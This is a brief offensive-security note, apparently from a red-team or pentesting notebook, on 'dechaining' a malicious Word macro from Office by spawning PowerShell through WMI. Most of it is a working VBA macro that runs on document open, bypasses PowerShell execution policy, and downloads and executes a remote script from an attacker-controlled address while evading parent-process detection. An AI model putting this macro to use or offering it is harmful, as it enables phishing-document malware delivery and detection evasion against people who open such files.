# Dechaining from MS Word with WMI

## Purpose

Address the issue of PowerShell being a child process of the Office program

## WMI - Windows Management Instrumentation

Use WMI from VBA to create a PowerShell process

## Winmgmts

WMI service withing SVCHOST process running under the LocalSystem account

<pre class="language-vba"><code class="lang-vba">Sub MyMacro
    strArg = "powershell -exec bypass -nop -c iex((new-object system.net.webclient).downloadstring('http://192.168.0.74/run.txt'))"
    GetObject("winmgmts:").Get("Win32_Process").Create strArg, Null, Null, pid
End Sub

Sub Document_Open()
  MyMacro
End Sub
<strong>
</strong><strong>Sub AutoOpen()
</strong>  MyMacro
End Sub
</code></pre>
